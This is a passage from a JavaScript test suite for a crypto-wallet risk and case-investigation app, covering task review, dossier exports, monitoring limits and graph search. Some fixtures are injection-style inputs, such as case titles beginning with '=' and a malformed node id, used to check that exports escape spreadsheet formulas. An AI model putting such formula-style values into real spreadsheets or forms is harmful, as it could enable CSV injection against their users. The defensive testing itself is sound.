    for (const text of [...HOSTILE, ...reasons, ...facts]) assert.ok(pdf.includes(text), `PDF ${lang}: ${text}`);
    // ZIP: the dossier keeps them exactly, the version text keeps the signal's exact body, the CSV and the PDF inside as above.
    const files = unzipSync(new Uint8Array(await (await get('zip', lang)).arrayBuffer()));
    assert.deepEqual(JSON.parse(Buffer.from(files['dossier.json'])).tasks.map(task => task.title), HOSTILE);
    assert.equal(JSON.parse(Buffer.from(files['version.json'])).signals[0].body, body);
    checkCsv(Buffer.from(files['dossier.csv']).toString());
    for (const text of [...HOSTILE, ...reasons, ...facts]) assert.ok(pdfText(documents.at(-1)).includes(text), `PDF in ZIP ${lang}: ${text}`);
  }
});

test('R2: «Просмотрено» is the close of the task route with the code `reviewed` and no reason; the radar\'s list shows it beside «Открыть», never on a high task', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const task = taskFixture({ kind: 'triage', source: 'monitor', origin_ref: 'wallet:tron:' + tron, title: 'wallet.risk_changed · tron', signal_count: 1,
    max_severity: 'low', priority: 'low' });
  db.tasks.push(task);
  const route = app.load('app/api/tasks/[id]/route');
  const act = (json, owner = 'alice') => route.POST(new Request(`https://wallet.example/api/tasks/${task.id}`, { method: 'POST',
    headers: { authorization: owner, 'content-type': 'application/json' }, body: JSON.stringify(json) }), { params: Promise.resolve({ id: task.id }) });
  // «Просмотрено» takes no reason; every other code still needs one; the code is no case decision.
  for (const body of [{ action: 'close', rev: 0, disposition: 'reviewed', reason: reasonOf('Looked at the wallet') },
    { action: 'close', rev: 0, disposition: 'reviewed', reason: '' }, { action: 'close', rev: 0, disposition: 'explained' },
    { action: 'close', rev: 0 }, { action: 'reviewed', rev: 0 }]) {
    const response = await act(body);
    assert.equal(response.status, 400, JSON.stringify(body));
    assert.deepEqual(await response.json(), { error: 'invalid_task' });
  }
  assert.deepEqual(db.transitions, []);
  assert.equal((await act({ action: 'close', rev: 0, disposition: 'reviewed' }, 'bob')).status, 404);
  const closed = await act({ action: 'close', rev: 0, disposition: 'reviewed' });
  assert.equal(closed.status, 200);
  assert.equal((await closed.json()).task.disposition, 'reviewed');
  assert.deepEqual(db.transitions.map(call => [call.p_owner, call.p_action, call.p_rev, call.p_detail]),
    [['bob', 'close', 0, { disposition: 'reviewed' }], ['alice', 'close', 0, { disposition: 'reviewed' }]]);
  // The list: «Просмотрено» only on an open task of radar signals in the radar's view; «Открыть» everywhere.
  const { createElement } = require('react');
  const { renderToStaticMarkup } = require('react-dom/server');
  const { TaskRow } = app.load('core/tasks/TaskList');
  const open = taskOf({ ...task, state: 'open', disposition: null, rev: 1 });
  const row = (props, lang = 'ru') => renderToStaticMarkup(createElement(TaskRow, { task: open, lang, review: () => undefined, ...props }));
  assert.match(row({ view: 'radar' }), />Просмотрено</);
  assert.match(row({ view: 'radar' }, 'en'), />Reviewed</);
  assert.match(row({ view: 'radar' }), />Открыть</);
  assert.doesNotMatch(row({ view: 'inbox' }), /Просмотрено/);
  assert.doesNotMatch(row({ view: 'radar', task: { ...open, state: 'done', disposition: 'reviewed' } }), />Просмотрено</);
  assert.doesNotMatch(row({ view: 'radar', task: { ...open, kind: 'todo', source: null, origin_ref: null } }), /Просмотрено/);
  // A high task (a list match or any other high signal) is not offered «Просмотрено»: it needs a decision with a reason.
  const high = { ...open, max_severity: 'high', priority: 'high' };
  assert.doesNotMatch(row({ view: 'radar', task: high }), /Просмотрено/);
  assert.doesNotMatch(row({ view: 'radar', task: high }, 'en'), /Reviewed/);
  assert.match(row({ view: 'radar', task: high }), /Сильный сигнал: нужно решение с причиной/);
  assert.match(row({ view: 'radar', task: high }, 'en'), /Strong signal: needs a decision with a reason/);
  assert.match(row({ view: 'radar', task: high }), />Открыть</);
  assert.doesNotMatch(row({ view: 'radar' }), /Сильный сигнал/);
  assert.doesNotMatch(row({ view: 'inbox', task: high }), /Сильный сигнал/);
  // The journal names the code like any other.
  const { detailLines } = app.load('programs/relay/audit/AuditJournal');
  const journal = { action: 'task.close', detail: JSON.stringify({ rev: 1, from: 'open', to: 'done', disposition: 'reviewed' }) };
  assert.deepEqual(detailLines(journal, 'ru'), ['Состояние: Новая → Закрыта', 'Код: Просмотрено']);
  assert.deepEqual(detailLines(journal, 'en'), ['State: New → Closed', 'Code: Reviewed']);
});

test('core 16 (C2): a case opened from a radar task whose report and personal lists hold traps exports none of them in any format', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  // The radar saves its report with the owner's personal matches; the owner's lists hold traps for the address and its peer.
  const reportId = '0f8b1a52-3c1e-4d47-9a52-6f0e0c1d2e3f';
  const trap = { address: tron, category: 'blacklist', label: 'TRAP-LABEL', reason: 'TRAP-NOTE', source: 'https://trap.example/TRAP-SOURCE',
    scope: 'address', listId: 'TRAP-LIST', updated_at: stamp };
  const report = { id: reportId, chain: 'tron', address: tron, score: 92, level: 'high', verdict: 'high', complete: true, methodologyVersion: 'tron-v2',
    coverage: 'monitoring_ofac_onchain', generatedAt: stamp, sources: [], facts: {},
    flags: [{ code: 'OFAC_SDN_MATCH', source: 'ofac_sdn', severity: 'high', params: { name: 'Public entry' } }],
    counterparties: [{ address: party, inUsdt: 0, outUsdt: 50, flags: [] }],
    evidence: [{ txId: 'd'.repeat(64), from: [tron], to: [party], amount: 50, asset: 'USDT', attribution: 'direct' }],
    personalMatches: [trap, { ...trap, address: party, scope: 'counterparty' }] };
  db.reports.push({ id: reportId, owner_id: 'alice', chain: 'tron', address: tron, created_at: stamp, report });
  for (const [chain, address] of [['tron', tron], ['tron', party]]) db.personalLabels.push({ id: checkId, owner_id: 'alice', chain, address, active: true,
    category: 'TRAP-CATEGORY', label: 'TRAP-LABEL', reason: 'TRAP-NOTE', source: 'https://trap.example/TRAP-SOURCE', list_name: 'TRAP-LIST', updated_at: stamp });
  // The radar's own signal for the rise: the personal match is dropped (C-33), the public list entry stays.
  const draft = app.load('programs/graph/radar/signal').radarSignal(report, [{ kind: 'personal_list', scope: 'address' }, { kind: 'list', code: 'OFAC_SDN_MATCH' }],
    '5b0e2a64-1c3d-4e5f-8a9b-0c1d2e3f4a5b');
  const body = JSON.stringify({ ...draft, sourceRef: { kind: 'report', id: reportId, sha256: 'e'.repeat(64) } });
  assert.doesNotMatch(body, /TRAP/);
  const task = taskFixture({ kind: 'triage', source: 'monitor', origin_ref: 'wallet:tron:' + tron, title: 'wallet.listed · tron TA4Wt1…PQxm', priority: 'high',
    signal_count: 1, max_severity: 'high' });
  db.tasks.push(task);
  db.taskSignals.set(task.id, [{ id: '7d1e5f0a-2b3c-4d5e-8f90-a1b2c3d4e5f6', received_at: stamp, body, sha256: sha256(body) }]);
  const tasks = app.load('app/api/tasks/[id]/route');
  const act = (json, owner = 'alice') => tasks.POST(new Request(`https://wallet.example/api/tasks/${task.id}`, { method: 'POST',
    headers: { authorization: owner, 'content-type': 'application/json' }, body: JSON.stringify(json) }), { params: Promise.resolve({ id: task.id }) });
  assert.equal((await act({ action: 'open_case', rev: 0, caseId: id, lang: 'ru' }, 'bob')).status, 404);
  assert.equal((await act({ action: 'open_case', rev: 5, caseId: id, lang: 'ru' })).status, 409);
  assert.equal(db.versions.length, 0);
  const opened = await act({ action: 'open_case', rev: 0, caseId: id, lang: 'ru' });
  assert.equal(opened.status, 200);
  assert.deepEqual(await opened.json(), { caseId: id });
  const [version] = db.versions;
  assert.deepEqual([version.document.addresses, version.document.signals.map(item => item.body), version.document.snapshots.map(item => item.id)],
    [[{ chain: 'tron', address: tron }], [body], [reportId]]);
  assert.doesNotMatch(JSON.stringify(version.document), /TRAP/);
  const get = (format, lang) => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=1&lang=${lang}&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  for (const lang of ['ru', 'en']) {
    for (const format of ['json', 'csv', 'xlsx', 'pdf', 'zip']) {
      const response = await get(format, lang);
      assert.equal(response.status, 200, `${format} ${lang}`);
      const bytes = new Uint8Array(await response.arrayBuffer());
      const texts = format === 'zip' ? Object.values(unzipSync(bytes)).map(file => Buffer.from(file).toString())
        : format === 'xlsx' ? workbookTexts(bytes).texts : [Buffer.from(bytes).toString('latin1'), Buffer.from(bytes).toString()];
      if (format === 'pdf' || format === 'zip') texts.push(pdfText(documents.at(-1)));
      for (const text of texts) assert.doesNotMatch(text, /TRAP/, `${format} ${lang}`);
      if (format === 'json') assert.deepEqual(JSON.parse(texts[1]).tasks.map(item => [item.id, item.state]), [[task.id, 'in_work']]);
    }
  }
});

test('PDF, CSV and JSON export the same historical TRON/BTC case version and preserve clickable evidence', async () => {
  const renderer = await import('@react-pdf/renderer');
  const pdfDocuments = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: document => pdfDocuments.push(document) });
  const trcEnd = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
  const btcEnd = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  const firstTx = 'e'.repeat(64);
  const secondTx = 'b'.repeat(64);
  const when = Date.parse(stamp);
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Case' } });
  await send(app.detail.PUT, { method: 'PUT', body: {
    baseVersion: 1, title: '=Старое дело', notes: 'Старая заметка, "кавычки"\nВторая строка', addresses: [tron, trcEnd, btc, btcEnd],
    positions: { [`a:${btc}`]: { x: -160, y: 240 } },
  } });
  const started = (await (await send(app.detail.GET)).json()).document;
  const makePath = (chain, from, to, txId, amount, offset) => ({
    id: txId.slice(0, 12), chain, savedAt: stamp,
    hops: [{ from, to, txId, amount, timestamp: when + offset, reportId: checkId, checkedAt: stamp }],
  });
  const paths = [makePath('tron', tron, trcEnd, firstTx, 17.25, -2000), makePath('bitcoin', btc, btcEnd, secondTx, 0.0003, -1000)];
  paths[0].criteria = { asset: 'USDT', from: '2026-11-28', through: '2026-11-28', minimumUnits: '17250000' };
  // Seed the immutable version as previous tracing tests already exercise the save flow.
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 2, p_document: { ...started, paths } });
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 3, p_document: { ...started, title: 'New title', notes: 'Updated', paths: [] } });

  const request = (format, version, owner = 'alice') => {
    const query = new URLSearchParams({ format, lang: 'ru' });
    if (version !== undefined) query.set('version', version);
    return app.dossier.GET(new Request(`https://wallet.example/api/cases/${id}/dossier?${query}`, {
      headers: owner ? { authorization: owner } : {},
    }), { params: Promise.resolve({ id }) });
  };
  assert.equal((await request('pdf', 3, null)).status, 401);
  assert.equal((await request('json', 3, 'bob')).status, 404);
  assert.equal((await request('xlsx', 3, 'bob')).status, 404);
  assert.equal((await request('csv', undefined)).status, 400);
  assert.equal((await request('pdf', 99)).status, 404);
  assert.equal((await request('html', 3)).status, 400);
  assert.equal((await request('json', ' 3')).status, 400);
  const [pdf, csv, json] = await Promise.all(['pdf', 'csv', 'json'].map(format => request(format, 3)));
  for (const [index, response] of [pdf, csv, json].entries()) {
    assert.equal(response.status, 200);
    assert.equal(response.headers.get('cache-control'), 'private, no-store');
    assert.equal(response.headers.get('content-disposition'), `attachment; filename="nexus-case-${id}-v3.${['pdf', 'csv', 'json'][index]}"`);
  }
  const record = await json.json();
  assert.equal(record.version, 3);
  assert.equal(record.versionCreatedAt, stamp);
  assert.equal(record.title, started.title);
  assert.equal(record.notes, started.notes);
  assert.deepEqual(record.paths, paths);
  assert.deepEqual(record.graph.nodes.find(node => node.address === btc), app.buildCaseGraph({ ...started, paths }).nodes.find(node => node.address === btc));
  assert.deepEqual(record.chronology.filter(item => item.type === 'path_transfer').map(item => item.txId), [firstTx, secondTx]);
  const refs = record.evidence.filter(item => item.type === 'path_saved');
  assert.deepEqual(refs.map(item => [item.id, item.chain]), paths.map(item => [item.id, item.chain]));
  assert.equal(new Set(record.evidence.map(item => item.reference)).size, record.evidence.length);
  assert.deepEqual(record.chronology.filter(item => item.type === 'path_saved').map(item => item.evidenceRef), refs.map(item => item.reference));
  const [, ...rows] = app.csvCells(await csv.text());
  assert.ok(rows.filter(row => row.length > 1).every(row => row[0] === id && row[1] === '3' && row.length === 14));
  assert.equal(rows[0][12], "'=Старое дело");
  assert.equal(rows[0][13], started.notes);
  assert.deepEqual(rows.filter(row => row[2] === 'evidence_reference').map(row => [row[5], row[12], row[13]]),
    record.evidence.map(item => [item.reference, item.type, item.id]));
  assert.deepEqual(rows.filter(row => row[2] === 'path_hop').map(row => [row[4], row[9], Number(row[10]), row[13]]),
    paths.map(path => [path.chain, path.hops[0].txId, path.hops[0].amount, checkId]));
  const [criteriaRow] = rows.filter(row => row[2] === 'path_search');
  assert.equal(criteriaRow[5], paths[0].id);
  assert.deepEqual(JSON.parse(criteriaRow[13]), paths[0].criteria);
  const bytes = Buffer.from(await pdf.arrayBuffer());
  assert.equal(bytes.subarray(0, 5).toString(), '%PDF-');
  const printed = pdfText(pdfDocuments[0]).replace(/\s+/g, " ");
  for (const value of ['Версия 3', started.title, 'Старая заметка', 'Граф кейса', 'Хронология', 'Сохранённые пути', tron, btc, firstTx, secondTx, '17,25 USDT', '0,0003 BTC',
    'с 2026-11-28 UTC', 'на каждом переходе ≥ 17,25 USDT']) {
    assert.ok(printed.includes(value), value);
  }
  assert.ok(!printed.includes('New title'));
  for (const item of refs) assert.ok(printed.includes(`${item.reference} ·`));
  assert.ok(bytes.includes(`https://tronscan.org/#/transaction/${firstTx}`));
  assert.ok(bytes.includes(`https://blockstream.info/tx/${secondTx}`));
  assert.deepEqual((await (await request('json', 4)).json()).paths, []);
  const excel = await request('xlsx', 3);
  assert.equal(excel.status, 200);
  assert.match(excel.headers.get('content-type'), /spreadsheetml/);
  assert.equal(excel.headers.get('content-disposition'), `attachment; filename="nexus-case-${id}-v3.xlsx"`);
  const { unzipSync } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
  const archive = unzipSync(new Uint8Array(await excel.arrayBuffer()));
  const worksheets = Object.entries(archive).filter(([name]) => name.endsWith('.xml')).map(([, xml]) => Buffer.from(xml).toString()).join('');
  for (const value of [firstTx, secondTx, '17.25', '0.0003', 'Транзакции', 'Условия поиска', 'на каждом переходе ≥ 17,25 USDT',
    'Доказательства', ...refs.map(item => item.reference)]) assert.ok(worksheets.includes(value), value);
  if (process.env.WALLET_DOSSIER_SAMPLE) fs.writeFileSync(process.env.WALLET_DOSSIER_SAMPLE, bytes);
});

test('analyst conclusion pins both networks to the cited version, handles retries and follows all exports', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [], historyCalls = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value), historyCalls });
  const addresses = [{ chain: 'tron', address: tron }, { chain: 'bitcoin', address: btc }];
  const snapshots = addresses.map((item, index) => ({ ...item, id: index ? checkId : id, checkedAt: stamp,
    graph: { nodes: [], edges: [], width: 1000, height: 620 } }));
  const initial = { title: 'Reviewed case', notes: 'Original notes', positions: {}, addresses, snapshots };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: initial });
  const body = { id: checkId, baseVersion: 1, text: '=Вывод по TRON и BTC', references: ['E2', 'E1'] };
  const put = (input, owner = 'alice') => send(app.conclusion.PUT, { body: input, method: 'PUT', owner });
  assert.equal((await put(body, 'bob')).status, 404);
  assert.equal((await put({ ...body, references: ['E99'] })).status, 400);
  assert.equal((await put({ ...body, references: ['E1', 'E1'] })).status, 400);
  const replies = await Promise.all([put(body), put(body)]);
  assert.deepEqual(replies.map(reply => reply.status), [200, 200]);
  const [saved, replay] = await Promise.all(replies.map(reply => reply.json()));
  assert.equal(saved.version, 2);
  assert.deepEqual(saved.document.conclusion, replay.document.conclusion);
  assert.deepEqual(saved.document.conclusion.citations.map(ref => [ref.reference, ref.chain]), [['E1', 'tron'], ['E2', 'bitcoin']]);
  assert.equal(saved.document.conclusion.evidenceVersion, 1);
  assert.equal((await put({ ...body, text: 'Different' })).status, 409);
  assert.equal((await (await send(app.detail.GET, { version: 1 })).json()).document.conclusion, undefined);

  const edited = await send(app.detail.PUT, { method: 'PUT', body: { baseVersion: 2, title: initial.title, notes: 'New notes', addresses: [btc], positions: {} } });
  assert.equal(edited.status, 200);
  const current = await edited.json();
  assert.equal(current.version, 3);
  assert.deepEqual(current.document.conclusion, saved.document.conclusion);
  assert.deepEqual(current.document.snapshots.map(item => item.id), [checkId]);
  assert.equal((await (await put(body)).json()).version, 2);
  assert.equal(db.versions.length, 3);

  const dossier = format => app.dossier.GET(new Request(`https://wallet.example/api/cases/${id}/dossier?version=3&lang=ru&format=${format}`, {
    headers: { authorization: 'alice' },
  }), { params: Promise.resolve({ id }) });
  const [json, csv, pdf, excel] = await Promise.all(['json', 'csv', 'pdf', 'xlsx'].map(dossier));
  for (const response of [json, csv, pdf, excel]) assert.equal(response.status, 200);
  const snapshot = await json.json();
  assert.deepEqual(snapshot.conclusion, saved.document.conclusion);
  assert.equal(snapshot.evidence[0].reference, 'E1');
  assert.equal(snapshot.evidence[0].chain, 'bitcoin');
  const csvRows = app.csvCells(await csv.text());
  const [conclusion] = csvRows.filter(row => row[2] === 'analyst_conclusion');
  assert.equal(conclusion[13], "'=Вывод по TRON и BTC");
  const sourceLinks = csvRows.filter(row => row[2] === 'conclusion_citation');
  assert.deepEqual(sourceLinks.map(row => new URL(row[12]).href.slice(new URL(row[12]).origin.length)),
    ['E1', 'E2'].map(ref => `/ru/cases/${id}?version=1#case-evidence-${ref}`));
  assert.ok(pdfText(documents[0]).includes('Вывод аналитика'));
  const pdfBytes = Buffer.from(await pdf.arrayBuffer());
  for (const ref of ['E1', 'E2']) assert.ok(pdfBytes.includes(`/ru/cases/${id}?version=1#case-evidence-${ref}`));
  const { unzipSync } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
  const worksheets = Object.values(unzipSync(new Uint8Array(await excel.arrayBuffer()))).map(xml => Buffer.from(xml).toString()).join('');
  for (const value of [body.text, 'Вывод аналитика', 'case-evidence-E1', 'case-evidence-E2']) assert.ok(worksheets.includes(value));
  assert.deepEqual(historyCalls, []);
});

test('wallet monitoring enforces limit, ownership, validation and archives without deleting related rows', async () => {
  const tracked = [
    { id, owner_id: 'alice', chain: 'tron', address: tron, active: true, current_report_id: checkId, next_check_at: stamp },
    { id: checkId, owner_id: 'alice', chain: 'bitcoin', address: btc, active: false, current_report_id: id, next_check_at: stamp },
    ...Array.from({ length: 4 }, (_, index) => ({ id: String(index), owner_id: 'alice', address: `other-${index}`, active: true, next_check_at: stamp })),
  ];
  const task = (owner, origin, state, created) => ({ id: crypto.randomUUID(), owner_id: owner, kind: 'triage', source: 'monitor', origin_ref: origin,
    state, signal_count: 2, created_at: created, updated_at: created });
  // Tasks of the radar signals in «Входящие» (ADR-047): an address shows its newest open task; a done one and another owner's stay out.
  const tasks = [task('alice', 'wallet:tron:' + tron, 'done', '2026-11-27T00:00:00Z'), task('alice', 'wallet:tron:' + tron, 'in_work', '2026-11-28T00:00:00Z'),
    task('alice', 'wallet:tron:' + tron, 'open', '2026-11-26T00:00:00Z'), task('bob', 'wallet:btc:' + btc, 'open', stamp), task('alice', 'wallet:btc:' + btc, 'done', stamp)];
  const history = { tasks, cases: [{ id: checkId }], reports: [{ id: checkId, chain: 'tron' }] };
  const before = structuredClone(history);
  const limitError = { message: 'Maximum 5 active monitors per user' };
  const db = { storageClient: () => ({
    from(table) {
      if (table === 'wallet_reports') {
        // The radar history of the list (R2): the owner's radar reports only; this test saves none.
        const query = { owner: undefined, select() { return query; }, eq(key, value) { if (key === 'owner_id') query.owner = value; return query; },
          in() { return query; }, order() { return query; }, async range() { assert.ok(query.owner); return { data: [] }; } };
        return query;
      }
      if (table === 'core_tasks') {
        let rows = tasks.slice();
        return { select(columns) { assert.equal(columns, 'id,origin_ref,state,signal_count,updated_at'); this.columns = columns.split(','); return this; },
          eq(key, value) { rows = rows.filter(row => row[key] === value); return this; },
          neq(key, value) { rows = rows.filter(row => row[key] !== value); return this; },
          in(key, values) { rows = rows.filter(row => values.includes(row[key])); return this; },
          async order(key, { ascending }) {
            rows.sort((a, b) => (a[key] < b[key] ? -1 : 1) * (ascending ? 1 : -1));
            return { data: rows.map(row => Object.fromEntries(this.columns.map(column => [column, row[column]]))) };
          } };
      }
      assert.equal(table, 'wallet_monitors');
      let rows = tracked.slice();
      let patch;
      return {
        eq(key, value) { rows = rows.filter(row => row[key] === value); return this; },
        neq(key, value) { rows = rows.filter(row => row[key] !== value); return this; },
        select() { return this; },
        update(value) { patch = value; return this; },
        async maybeSingle() {
          const row = rows[0];
          if (row && patch?.active && !row.active && tracked.filter(item => item.owner_id === row.owner_id && item.active).length >= 5) return { error: limitError };
          if (row && patch) Object.assign(row, patch);
          return { data: row ?? null };
        },
        then(resolve) { return Promise.resolve({ count: rows.length }).then(resolve); },
      };
    },
    async rpc(name, args) {
      if (name === 'list_monitored_wallets') return { data: tracked.filter(row => row.owner_id === args.p_owner && row.next_check_at !== 'infinity') };
      assert.equal(name, 'start_wallet_monitor');
      const row = tracked.find(row => row.address === args.p_report.address);
      const next = { owner_id: args.p_owner, address: args.p_report.address, chain: args.p_report.chain, active: true, label: args.p_label, next_check_at: stamp };
      if (row) Object.assign(row, next);
      else tracked.push({ id: crypto.randomUUID(), ...next });
      return { data: checkId };
    },
  }) };
  const app = loadApp(db, { monitoredWallets: true, bitcoinOutage: true });
  const request = (body, owner = 'alice') => new Request('https://wallet.example/api/monitoring', {
    method: body ? 'POST' : 'GET', headers: owner ? { authorization: owner } : {},
    body: body ? JSON.stringify(body) : undefined,
  });
  const status = (address, owner) => app.monitoring.GET(new Request('https://wallet.example/api/monitoring?' + new URLSearchParams({address}),
    {headers:owner?{authorization:owner}:{}}));
  assert.equal((await status(tron)).status,401);
  assert.deepEqual(await (await status(tron,'bob')).json(),{monitor:null});
  assert.deepEqual(await (await status(tron,'alice')).json(),{monitor:{id,active:true}});
  assert.deepEqual(await (await status(btc,'alice')).json(),{monitor:{id:checkId,active:false}});
  assert.equal((await status('not-a-wallet','alice')).status,400);
  const listed = (await (await app.monitoring.GET(request())).json()).wallets;
  assert.deepEqual(listed.map(row => row.task), [{ id: tasks[1].id, state: 'in_work', signal_count: 2, updated_at: tasks[1].updated_at }, null, null, null, null, null]);
  const act = (body, owner) => app.monitoring.POST(request(body, owner));
  assert.equal((await act({ action: 'rename', id, label: ' чужое ' }, 'bob')).status, 404);
  assert.equal((await act({ action: 'archive', id }, 'bob')).status, 404);
  assert.deepEqual((await (await app.monitoring.GET(request(null, 'bob'))).json()).wallets, []);
  assert.equal((await act({ action: 'add', address: 'invalid' })).status, 400);
  assert.equal((await act({ action: 'add', address: party })).status, 409);
  assert.equal((await act({ action: 'resume', id: checkId })).status, 409);
  assert.equal((await act({ action: 'pause', id })).status, 200);
  assert.equal(tracked[0].active, false);
  assert.equal(tracked[0].next_check_at, stamp);
  assert.equal((await act({ action: 'resume', id: checkId })).status, 200);
  assert.equal(tracked[1].active, true);
  assert.equal((await act({ action: 'pause', id: checkId })).status, 200);
  assert.equal((await act({ action: 'rename', id, label: ' TRON spare ' })).status, 200);
  assert.equal(tracked[0].label, 'TRON spare');
  assert.equal((await act({ action: 'archive', id })).status, 200);
  assert.equal((await act({ action: 'resume', id })).status, 404);
  assert.deepEqual(await (await status(tron,'alice')).json(),{monitor:null});
  assert.equal(tracked[0].next_check_at, 'infinity');
  assert.ok(!(await (await app.monitoring.GET(request())).json()).wallets.some(row => row.id === id));
  assert.deepEqual(history, before);
  assert.equal((await act({ action: 'add', address: btc })).status, 503);
  assert.equal((await act({ action: 'add', address: tron })).status, 200);
  assert.equal(tracked[0].active, true);
  assert.deepEqual(history, before);
});

test('graph library searches only owned cases and counts nodes from the current saved version', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const graphRequest = (query, owner = 'alice') => app.graphLibrary.GET(new Request(`https://wallet.example/api/graphs?${query}`, {
    headers: { authorization: owner },
  }));
  assert.equal((await send(app.collection.POST, { method: 'POST', body: { id, title: 'Follow funds' } })).status, 201);
  const saved = await send(app.detail.PUT, { method: 'PUT', body: {
    baseVersion: 1, title: 'Follow funds', notes: '', addresses: [tron, btc], positions: {}, snapshotId: checkId,
  } });
  assert.equal(saved.status, 200);
  const response = await graphRequest('title=FUNDS');
  assert.equal(response.headers.get('Cache-Control'), 'private, no-store');
  const { graphs, more } = await response.json();
  assert.equal(more, false);
  assert.deepEqual(graphs.map(({ id, current_version, nodes, edges }) => [id, current_version, nodes, edges]), [[id, 2, 3, 1]]);
  assert.equal(graphs[0].preview.points.length, 3);
  assert.equal(graphs[0].preview.lines.length, 1);
  assert.equal(graphs[0].preview.partial, false);
  assert.deepEqual((await (await graphRequest('title=funds', 'bob')).json()).graphs, []);
  assert.deepEqual((await (await graphRequest('title=other')).json()).graphs, []);
});

test('graph library normalizes addresses and hashes and describes the saved version that contains the match', async () => {
  const hash = 'b'.repeat(64);
  const db = mockDatabase({ graphVersionMatches: [{
    id, title: 'Earlier graph', current_version: 4, updated_at: stamp, matched_version: 2, matched_chains: ['tron'],
    document: { title: 'Earlier graph', notes: '', addresses: [{ chain: 'tron', address: tron }],
      snapshots: [], positions: {}, paths: [{ chain: 'tron', hops: [{ from: tron, to: party, amount: 14, txId: hash }] }] },
  }] });
  const { graphLibrary } = loadApp(db);
  const search = (q, mode = 'auto', owner = 'alice', page = '0') => graphLibrary.GET(new Request(
    `https://wallet.example/api/graphs?${new URLSearchParams({ q, mode, page, owner: 'another' })}`,
    { headers: owner ? { authorization: owner } : {} },
  ));
  assert.equal((await search(tron, 'auto', '')).status, 401);
  assert.equal((await search('short', 'address')).status, 400);
  assert.equal((await search('invalid', 'transaction')).status, 400);
  assert.equal((await search(btc, 'address', 'alice', '-1')).status, 400);

  const addressResult = await (await search(`tron:${tron}`)).json();
  assert.deepEqual(addressResult.graphs[0].match, { version: 2, kind: 'address', chains: ['tron'], section: 'graph', value: tron });
  assert.equal(addressResult.graphs[0].current_version, 4);
  assert.equal(addressResult.graphs[0].preview.points.length, 2);
  assert.equal(addressResult.graphs[0].preview.lines.length, 1);
  assert.equal(addressResult.graphs[0].document, undefined);
  const txResult = await (await search(`0x${hash.toUpperCase()}`, 'transaction', 'alice', '2')).json();
  assert.deepEqual(txResult.graphs[0].match, { version: 2, kind: 'transaction', chains: ['tron'], section: 'graph', value: hash });
  assert.deepEqual(db.searches.at(-1), { p_owner: 'alice', p_kind: 'transaction', p_query: hash, p_offset: 40, p_chain: null });
  const materialResult = await (await search(btc, 'address')).json();
  assert.equal(materialResult.graphs[0].match.section, 'evidence');
  assert.deepEqual(db.searches.at(-1), { p_owner: 'alice', p_kind: 'address', p_query: btc, p_offset: 0, p_chain: 'bitcoin' });
  assert.deepEqual((await (await search(hash, 'auto', 'bob')).json()).graphs, []);
});

test('graph library opens a saved label or entity at the exact node and preserves access checks', async () => {
  const entityId = 'e:fixture-organisation';
  const nodeId = `a:${tron}`;
  const document = { title: 'Earlier title', notes: '', addresses: [{ chain: 'tron', address: tron }],
    snapshots: [{ graph: { nodes: [{ id: entityId, type: 'entity', label: 'Synthetic Association', risk: 'none' }], edges: [] } }],
    positions: {}, nodeViews: { [nodeId]: { label: 'Review 50%', hidden: true } },
  };
  const version = { id, title: document.title, current_version: 3, updated_at: stamp, matched_version: 2, document };
  const db = mockDatabase({ graphNameMatches: [
    { ...version, match_kind: 'label', match_node: nodeId, match_name: 'Review 50%' },
    { ...version, match_kind: 'entity', match_node: entityId, match_name: 'Synthetic Association' },
  ] });
  const app = loadApp(db);
  const search = (q, mode = 'auto', owner = 'alice') => app.graphLibrary.GET(new Request(
    `https://wallet.example/api/graphs?${new URLSearchParams({ q, mode, owner: 'bob' })}`,
    { headers: owner ? { authorization: owner } : {} },
  ));
  assert.equal((await search('Review', 'label', '')).status, 401);
  assert.deepEqual((await (await search('Review', 'label', 'bob')).json()).graphs, []);
  const response = await search('  50% ', 'label');
  assert.equal(response.status, 200);
  const { graphs } = await response.json();
  assert.deepEqual(db.searches.at(-1), { p_owner: 'alice', p_kind: 'label', p_query: '50%', p_offset: 0 });
  const entityResult = (await (await search('Association', 'entity')).json()).graphs[0];
  for (const [result, node, nameKind] of [[graphs[0], nodeId, 'label'], [entityResult, entityId, 'entity']]) {
    assert.equal(result.document, undefined);
    assert.equal(result.match.version, 2);
    assert.equal(result.current_version, 3);
    assert.equal(result.match.nameKind, nameKind);
    const params = app.graphFocus.graphLibraryFocusQuery(result.match);
    const focus = await app.parseGraphLibraryFocus(undefined, undefined, params.get('node'));
    assert.deepEqual(app.graphFocus.graphFocusMatches(app.buildCaseGraph(document), focus), [{ id: node, nodes: [node] }]);
  }
  assert.equal(await app.parseGraphLibraryFocus(tron, undefined, nodeId), undefined);
  assert.equal(await app.parseGraphLibraryFocus(undefined, undefined, 'a:":#case-graph'), undefined);
});

test('saved TRON and BTC transfer notes open on the graph even when the edge is gone', async () => {
  for (const [chain, asset, address] of [['tron', 'USDT', tron], ['bitcoin', 'BTC', btc]]) {
    const txId = 'ab'.repeat(32);
    const document = { title: 'Notes', notes: '', addresses: [], snapshots: [], positions: {},
      annotations: [{ id: checkId, text: 'Review transfer', x: 40, y: 80, transfer: { asset, from: address, to: address, txId } }] };
    const app = loadApp(mockDatabase({ graphVersionMatches: [{ id, title: 'Notes', current_version: 5,
      updated_at: stamp, matched_version: 3, matched_chains: [chain], document }] }));
    for (const q of [address, txId]) {
